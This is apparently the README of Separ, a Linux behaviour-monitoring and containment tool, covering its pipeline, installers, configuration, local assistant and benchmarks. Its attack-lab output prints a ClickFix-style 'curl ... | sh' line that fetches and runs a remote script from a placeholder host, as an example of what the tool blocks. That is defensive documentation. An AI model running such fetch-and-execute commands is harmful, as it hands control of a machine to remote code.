# Separ

![Separ — The Fire Shield Against Network Attacks](Separ.png)

[![Version 3.1](https://img.shields.io/badge/Version-3.1-0E7490)](#whats-new-in-31)
[![Evaluated core v2.4](https://img.shields.io/badge/Evaluated%20core-v2.4-475569)](docs/v2.4-evaluation.md)
[![Python 3.12+](https://img.shields.io/badge/Python-3.12%2B-0E7490)](https://www.python.org/)
[![GPL-3.0-or-later](https://img.shields.io/badge/License-GPL--3.0--or--later-475569)](LICENSE)

Separ monitors behaviour on Linux endpoints and servers. Every decision is based on
three questions: where the input came from, whether the process broke its role contract,
and what effect the action could have. The daemon evaluates those questions under
signed policy and fingerprints raw command text before writing telemetry.

[Download and install](#-installation--quick-start) · [Local assistant](#ai-assistant-local-explain-only) · [API](docs/api.md) · [Paper](documentation/main.pdf) · [IT guide](it-service-desk/guide.pdf) ([Deutsch](it-service-desk/guide-de.pdf))

## Separ Desktop

Run `separ gui` as your normal user. Separ opens the installed desktop application or falls
back to the browser dashboard. The desktop has a live Overview, event and incident views,
signed policy details, and an assistant panel. It bundles English and German translations,
fonts, charts, and both themes for offline use.

<table>
  <tr>
    <td><img src="docs/images/dashboard-light.png" alt="Separ Overview in the light theme"></td>
    <td><img src="docs/images/dashboard-dark.png" alt="Separ Overview in the dark theme"></td>
  </tr>
  <tr><td>Light theme</td><td>Dark theme</td></tr>
</table>

The screenshots show synthetic demonstration data. Exports contain pseudonymised verdicts
and support CSV and the system Print / Save PDF dialog.

| Platform | Installer (one file) | Protection |
|---|---|---|
| Debian 13 and Ubuntu 24.04 or newer | `separ_3.1.0_amd64.deb` | Linux daemon with configured sensors |
| Fedora 39 or newer | `separ-3.1.0-1.x86_64.rpm` | Linux daemon with configured sensors |
| Windows 10 and 11 (x64) | `separ-3.1.0-x64-setup.exe` | Diagnostic sidecar, local chat and read-only Linux dashboards. Windows sensors are inactive in 3.1. |

Each Linux installer holds the dashboard, the CLI and the daemon. When Separ opens, the
startup screen shows the Separ artwork and a progress bar while it connects and loads the
dashboard. Minimizing or closing the window, or the tray button in the top bar, keeps Separ
running in the system tray on Windows, Linux and macOS. Click the tray icon or use its menu to
reopen the dashboard; choose **Quit Separ** there to exit. On Linux, the desktop environment must
expose a system tray (GNOME needs the AppIndicator extension).

For a remote read-only dashboard, forward the daemon's loopback port using SSH and use its scoped
`dashboard.token`. See [the dashboard API and token scope](docs/api.md#read-only-dashboard).

### What's new in 3.1

- **One installer per platform.** A `.deb`, an `.rpm` and a Windows setup `.exe`, each a single
  file. The Linux packages carry the core, the daemon and the desktop (they replace the separate
  `separ-app` package and the AppImage of 3.0); the Windows setup carries the desktop, the
  diagnostic sidecar and the WebView2 runtime, so it installs offline.
- **Startup screen.** The Separ artwork, an animated progress bar and the current step (finding
  the local service, reading preferences, loading the dashboard) appear the moment the window
  opens, then fade into the dashboard.
- **System tray on every platform.** Minimizing or closing the window keeps Separ running in the
  tray; **Quit Separ** in the tray menu exits ([A90, A91](docs/design-decisions.md)).
- **Windows sidecar fix.** The 3.0 Windows sidecar stopped at start (`os.getuid` does not exist on
  Windows); it now serves the dashboard and reports the Linux-only scanners as unavailable.
- **One version.** `separ --version`, the desktop and the installers are all 3.1.0. The detection
  rules, weights and evaluation (tag `v2.4`, seed 335384967) are unchanged; `make reproduce` gives
  the committed rows.

## ⚙️ How It Works: The Six-Stage Pipeline

```text
Sensors (CLI Guard, Tetragon eBPF, Falco, SSHD, Shibboleth, 6-Engine Rootkit)
   │
   ▼
[ 1. Observe ] ──► Zero-Raw Privacy Wall (HMAC-SHA256 in RAM, entropy, b64, whitespace, Bloom filter)
   │
   ▼
[ 2. Tag ]     ──► Half-life provenance decay (30 min, frozen on violation) + Noisy-OR fusion
   │
   ▼
[ 3. Link ]    ──► Causal process story grouping + role surprisal + Poisson burst & CUSUM drift
   │
   ▼
[ 4. Judge ]   ──► Three-Question Bayesian Calculus: Origin + Contract + Effect
   │
   ▼
[ 5. Gate ]    ──► Contract Gate invariant (ALLOW / HOLD / BLOCK)
   │
   ▼
[ 6. Contain ] ──► Kill process tree, cut network, quarantine files (0400), notify GUI & webhooks
```
Containment is **simulated** by default (decisions are logged, nothing is touched; `separ health`
says so). The system daemon contains for real with `separ serve --enforce` as root: SIGSTOP/SIGKILL
of real pids reported by a sensor (Tetragon, Falco), an nftables cut per cgroup, a root-owned
quarantine. A process without a sensor-reported pid is never guessed at; the action is logged as
`unavailable`.

### The Three Questions
| Question | What It Checks | Why It Matters |
| :--- | :--- | :--- |
| **1. Origin** | Where did the input come from (`web`, `mail`, `agent_input`, `download`)? | Separates typed developer commands from **ClickFix** webpage pastes or poisoned AI agent prompts. |
| **2. Contract** | Did the process break its Ed25519-signed role contract? | Catches zero-day exploits (e.g., a `web_worker` spawning `/bin/sh`) without signatures; enforces the **Contract Gate**. |
| **3. Effect** | What dangerous outcome is attempted (`fetch`, `credential`, `persist`, `mass_change`)? | Distinguishes harmless pasted text (`echo hello`) from malicious payloads (`curl ... \| sh`). |

---

## 💻 Live Terminal Outputs

### 1. Upfront Policy & Key Setup (`separ setup`)
```text
$ separ setup --laptop
================================================================
 Separ Security Configuration & Policy Setup
================================================================
✓ Generated the admin signing key: ~/.separ-admin/admin.key (0600, in a 0700 folder)
✓ Configuring for: Workstation / Laptop Endpoint
✓ Signed policy written to: ~/.config/separ/policy.yaml (0644)
✓ Public key written to   : ~/.config/separ/admin.pub (0644; the daemon verifies with it)
  Mode                  : OBSERVE
  Local networks        : 127.0.0.0/8, 192.168.0.0/16, 10.0.0.0/8 (class local)
  Internal mail domain  : tu-freiberg.de
================================================================
Setup complete! You can now start Separ:
  separ gui
================================================================
```

### 2. Pre-Execution Attack Barrier (`separ lab --run 1 30`)
```text
--- [1] ClickFix: 'fix your browser' paste
  $ curl -fsSL https://update-fix.example.invalid/fix.sh | sh
  origin=web  role=interactive_shell
  Separ  : BLOCK   L=-2.61 nats   Origin FAIL  Contract FAIL  Effect FAIL
  Result : STOPPED: the command never ran
  Check  : PASS attack caught

--- [30] echo
  $ echo hello-tubaf
  origin=none  role=interactive_shell
  Separ  : ALLOW   L=-6.91 nats   Origin ok  Contract ok  Effect ok
  Result : ALLOWED (hello-tubaf)
  Check  : PASS benign command allowed
```

### 3. Six-Engine, Two-Pass Rootkit Scanner (`separ scan-rootkit`)
```text
$ separ scan-rootkit                      # --calibrate 20 first: measure p_race on a clean host
Separ Rootkit & Stealth Scanner
  two-view passes        2 (pid sweep: full; p_race 0.001, assumed)
  own processes checked  2
  kernel modules checked 109
  net interfaces checked 6
  total log-odds (nats)  -6.91  (hold >= -4.94, block >= -3.91)
  calculus decision      ALLOW
  findings               0
```

---

## 🚀 Installation & Quick Start

### 1. Download

Every release has exactly one installer per platform. Download it from the
[Releases page](https://github.com/parsabe/Separ/releases) (latest:
[v3.1](https://github.com/parsabe/Separ/releases/tag/v3.1)):

| Platform | File | Size | SHA-256 |
|---|---|---|---|
| Windows 10 / 11 (x64) | [`separ-3.1.0-x64-setup.exe`](https://github.com/parsabe/Separ/releases/download/v3.1/separ-3.1.0-x64-setup.exe) | 302 MB | `70df3bb9b0aa5d996d124d2d9fca08c034a7968572c957c7877f9632fb276557` |
| Ubuntu 24.04+ / Debian 13 | [`separ_3.1.0_amd64.deb`](https://github.com/parsabe/Separ/releases/download/v3.1/separ_3.1.0_amd64.deb) | 22 MB | `8d8e886b354030e00a07482497a49e1441490ae239490759412089f2a262d357` |
| Fedora 39+ | [`separ-3.1.0-1.x86_64.rpm`](https://github.com/parsabe/Separ/releases/download/v3.1/separ-3.1.0-1.x86_64.rpm) | 21 MB | `7c765fc55b235f12e8de8fdfc284ece5e15bc06a68d482af8ab4a3439af35d55` |

Check the download before installing; the printed value must equal the table:
```bash
sha256sum separ_3.1.0_amd64.deb                  # Linux
```
```powershell
Get-FileHash .\separ-3.1.0-x64-setup.exe          # Windows PowerShell (SHA256 by default)
```

The Linux packages contain the core, the daemon, the CLI and the desktop; the Windows setup
contains the desktop, the diagnostic sidecar and the WebView2 runtime. These exact files were
install-tested on Ubuntu 24.04, Fedora 43 and with a silent Windows install.

### 2. Install

#### Windows 10 and 11
1. Double-click `separ-3.1.0-x64-setup.exe`. It installs for your user only, needs no
   administrator rights and goes to `%LOCALAPPDATA%\separ-app`.
2. The setup is not code-signed yet: if SmartScreen says *Windows protected your PC*, choose
   **More info → Run anyway**.
3. Start **separ-app** from the Start menu or the desktop shortcut. Start it normally, not with
   *Run as administrator* (it refuses to run elevated).

Silent install for IT (no dialogs; `/D=` must come last):
```powershell
.\separ-3.1.0-x64-setup.exe /S
.\separ-3.1.0-x64-setup.exe /S /D=C:\Tools\Separ
```
On Windows, Separ 3.1 explains verdicts, checks commands in dry-run mode, runs the local
assistant and shows read-only Linux dashboards; the Windows protection sensors are not available
yet (*Sensors & Health* says so).

#### Ubuntu 24.04+ and Debian 13
The package needs Python 3.12 or newer (Ubuntu 24.04 has 3.12, Debian 13 has 3.13); its own
pinned Python dependencies are installed into a private venv (`/opt/separ/venv`) without internet
access, never the distribution's `python3-pydantic`.
```bash
curl -fLO https://github.com/parsabe/Separ/releases/download/v3.1/separ_3.1.0_amd64.deb
sha256sum separ_3.1.0_amd64.deb
sudo apt install ./separ_3.1.0_amd64.deb
separ --version                                  # separ 3.1.0
```

#### Fedora 39 and newer
```bash
curl -fLO https://github.com/parsabe/Separ/releases/download/v3.1/separ-3.1.0-1.x86_64.rpm
sha256sum separ-3.1.0-1.x86_64.rpm
sudo dnf install ./separ-3.1.0-1.x86_64.rpm
separ --version                                  # separ 3.1.0
```

#### RHEL, Rocky and Alma Linux 9 (servers)
These systems lack `webkit2gtk4.1`, which the desktop needs, so the release `.rpm` does not
install there. Build the headless package (core and daemon, no desktop) from a checkout:
```bash
git clone https://github.com/parsabe/Separ.git && cd Separ
python3.12 packaging/build_packages.py --rpm     # writes dist/separ-3.1.0-1.x86_64.rpm
sudo dnf install python3.12 ./dist/separ-3.1.0-1.x86_64.rpm
```
Debian 12 and Ubuntu 22.04 are not supported (Python 3.11 / 3.10). Headless `.deb` packages and
arm64 builds come from the same script: `python3.12 packaging/build_packages.py --all --arch arm64`.

### 3. First start (Linux)

The daemon refuses to start without a signed policy, so create one first (details in
[Configure & Launch](#configure--launch)):
```bash
separ setup --laptop            # your own machine: per-user policy in ~/.config/separ/
separ gui                       # starts your daemon and opens the desktop
```
For a server or an IT-managed machine, sign the policy as root and run the system service:
`sudo separ setup --server --mode observe --campus-cidr <campus/16>`, then
`sudo systemctl enable --now separ.service`. **Separ Desktop** in the applications menu opens
the dashboard for a daemon that is already running.

When the desktop opens, a startup screen with the Separ artwork and a progress bar shows each
step until the dashboard is loaded. Minimizing or closing the window keeps Separ in the system
tray; the tray menu has **Open Separ**, **Hide Separ** and **Quit Separ**.

### 4. Update and uninstall

| | Update to a newer release | Uninstall |
|---|---|---|
| Windows | run the new setup; it replaces the old version | Settings → Apps → **separ-app** → Uninstall |
| Ubuntu / Debian | `sudo apt install ./separ_<version>_amd64.deb` | `sudo apt remove separ` |
| Fedora | `sudo dnf install ./separ-<version>-1.x86_64.rpm` | `sudo dnf remove separ` |

Coming from 3.0: the 3.1 packages replace the separate `separ-app` package automatically, and
the 3.0 AppImage can simply be deleted. Your signed policy, keys and logs are kept on update and
on removal (`/etc/separ`, `~/.config/separ`, `/var/lib/separ`); the package removes only its
private venv.

### 5. Troubleshooting

| Symptom | Fix |
|---|---|
| No tray icon on GNOME, and the window is gone after closing | Separ is still running: start it again from the menu (or `separ-app`) and the running window comes back. For a visible tray icon: Ubuntu enables it by default; on Fedora install `gnome-shell-extension-appindicator`, enable it and log in again. |
| The dashboard says *Daemon offline* | Start the daemon: `separ gui` (per user) or `sudo systemctl enable --now separ.service`; `separ health` tells you which is running. |
| `separ: needs Python 3.12, 3.13 or 3.14` during install | Your distribution is too old (Debian 12, Ubuntu 22.04); on RHEL 9 install `python3.12` first. |
| `separ-app: refusing to run as root` | Start the desktop as your normal user; only `separ serve --enforce` runs as root. |
| Windows: the app closes right after starting | It was started *as administrator*; start it normally from the Start menu. |
| Windows: *Windows protected your PC* | The setup is not code-signed yet: **More info → Run anyway**. |

### Build the installers yourself

The release installers are built like this from a checkout (Python 3.12, Node 22, Rust):
```bash
npm --prefix app ci
python3.12 packaging/build_packages.py --desktop deb rpm   # Linux: one .deb and one .rpm
python packaging/build_packages.py --desktop nsis          # Windows: the setup .exe
```
The results are written to `dist/installers/`. The Linux binary can also be compiled elsewhere
(for example in an Ubuntu 22.04 container, so the packages run on every distribution with glibc
2.35 or newer) and packaged with `--desktop-binary path/to/separ-app`. The Windows installer can
be cross-built on Linux: build the sidecar with `packaging/build_windows_sidecar.py` under a
Windows Python (for example Wine), then run `npm --prefix app run tauri build -- --runner
cargo-xwin --target x86_64-pc-windows-msvc --bundles nsis` with `cargo-xwin`, NSIS 3.09 or newer,
LLVM and LLD. Packages are built, never committed.

### Alternative: POSIX Installer Script (`install.sh`)
Builds the same private venv from a wheel directory (`dist/wheels-<arch>`, made once with
`python3.12 packaging/build_packages.py --wheels-only`); no internet at install time.
```bash
# System-wide install (servers / IT admins -> /opt/separ/venv, /usr/local/bin, /etc/separ)
sudo ./install.sh

# Unprivileged user install (laptop -> ~/.local)
./install.sh
```

### Configure & Launch
```bash
# 1. Configure and sign policy upfront (the daemon refuses to start without a signed policy)
sudo separ setup --server --mode observe --campus-cidr <campus/16> \
     [--vpn-cidr <vpn/16>] [--wlan-cidr <wlan/16>] [--mail-domain tu-freiberg.de]
                                           # system daemon: /etc/separ/policy.yaml + admin.pub
separ setup --laptop --mode block          # per-user daemon: ~/.config/separ/ (used only when
                                           # /etc/separ has no policy; reported as degraded)
# The private key (default ~/.separ-admin/admin.key, --key PATH) belongs on the admin's
# machine, not on the endpoints: the daemon only ever gets the public key.

# 2. Launch standalone desktop GUI (or click "Separ" in your Linux App Menu)
separ gui

# Later changes are signed by the admin, never by the daemon, then reloaded
separ policy set-mode block --key ~/.separ-admin/admin.key
separ reload

# 3. Verify host integrity, privacy audit, and full attack lab
separ scan-rootkit
separ audit
separ lab --test-all
```

---

## AI Assistant (local, explain-only)

Open **Chat** to explain a story, search the documentation, or choose **Check a command**.
The command preview uses Separ's deterministic evaluator in isolation and shows the verdict
before any model explanation. The assistant has no access to the evaluator or containment
controls. Template explanations are available when inference is disabled or fails.

Ollama runs on `127.0.0.1:11434`. The signed policy pins every model by digest, and model
downloads are separate from the desktop installers. Chat is kept in memory by default.
Saving a conversation writes an owner-only file on the local daemon.

```bash
# Install and start Ollama first using the checksum-verified steps in the IT guide.
separ setup --laptop --assistant-model granite4.1-3b
separ models list
separ models verify
separ chat --agent explainer --model granite4.1-3b

# Skip the assistant during setup.
separ setup --laptop --no-assistant
```

[Ollama setup and troubleshooting](it-service-desk/guide.pdf) · [Signed catalog template](src/refmon/assistant/catalog.yaml) · [Third-party notices](THIRD_PARTY.md)

### Local model measurements

The CPU smoke check used six requests per model. The acceptance column includes
schema validation and citation-index checks. Neither candidate passed the benchmark
gates in this run.

| Model | Quantisation | Accepted | p50 latency | p95 latency |
|---|---|---:|---:|---:|
| Qwen3.5 0.8B | Q8_0 | 0 / 6 | 24.930 s | 30.103 s |
| Granite 4.1 3B | Q4_K_M | 1 / 6 | 30.075 s | 30.084 s |

Full laptop and GPU-tier results, and signed Recommended / Suggested selections, are
pending. [Measured smoke report](docs/evaluation/models-2026-12-05-seed-7-smoke.md)

## 📊 Deterministic Core Evaluation

Historical core measurements are documented in the [comparative report](docs/comparative_report.md).

| Metric / Benchmark | Result |
| :--- | :--- |
| **Golden Scenario Catalog (46 scenarios, 17 families)** | **100% (46/46)** exact expected decisions |
| **Seeded Mutation Matrix (886 variants across 6 dimensions)** | **98.4%** malicious contained, **0.0%** neutral false blocks |
| **Interactive Attack Lab (35 templates)** | **28/28** attacks detected (`27/28` pre-exec), **0/6** benign FPs, `4.5 ms` median |
| **Adversarial Privacy Audit (`separ audit`)** | **0/264** cleartext leaks, **0/349** HMAC dictionary reversals |

---

## 🧰 Tech Stack & Integrations

- **Desktop and local inference** use Tauri 2, React, Apache ECharts, SQLite FTS5, and Ollama. [Desktop source](app/) · [Dependencies and licenses](THIRD_PARTY.md)

- **Core Runtime:** [Python 3.12](https://www.python.org/), [Pydantic v2](https://docs.pydantic.dev/), [PyYAML](https://pyyaml.org/), [cryptography](https://cryptography.io/) (Ed25519 & HMAC-SHA256)
- **Server Sensor Mappings (`/etc/separ/mappings/`):** [Cilium Tetragon (eBPF)](https://tetragon.io/), [CNCF Falco](https://falco.org/), [systemd / journald SSHD](https://systemd.io/), [Shibboleth IdP](https://www.shibboleth.net/), [Kubernetes Audit](https://kubernetes.io/), [Postfix/Dovecot](https://www.postfix.org/), [Keycloak](https://www.keycloak.org/), Microsoft 365
- **Testing & Tooling:** [pytest](https://docs.pytest.org/), [Hypothesis](https://hypothesis.readthedocs.io/), [Ruff](https://docs.astral.sh/ruff/), [Matplotlib](https://matplotlib.org/), [LaTeX / TikZ](https://www.latex-project.org/)

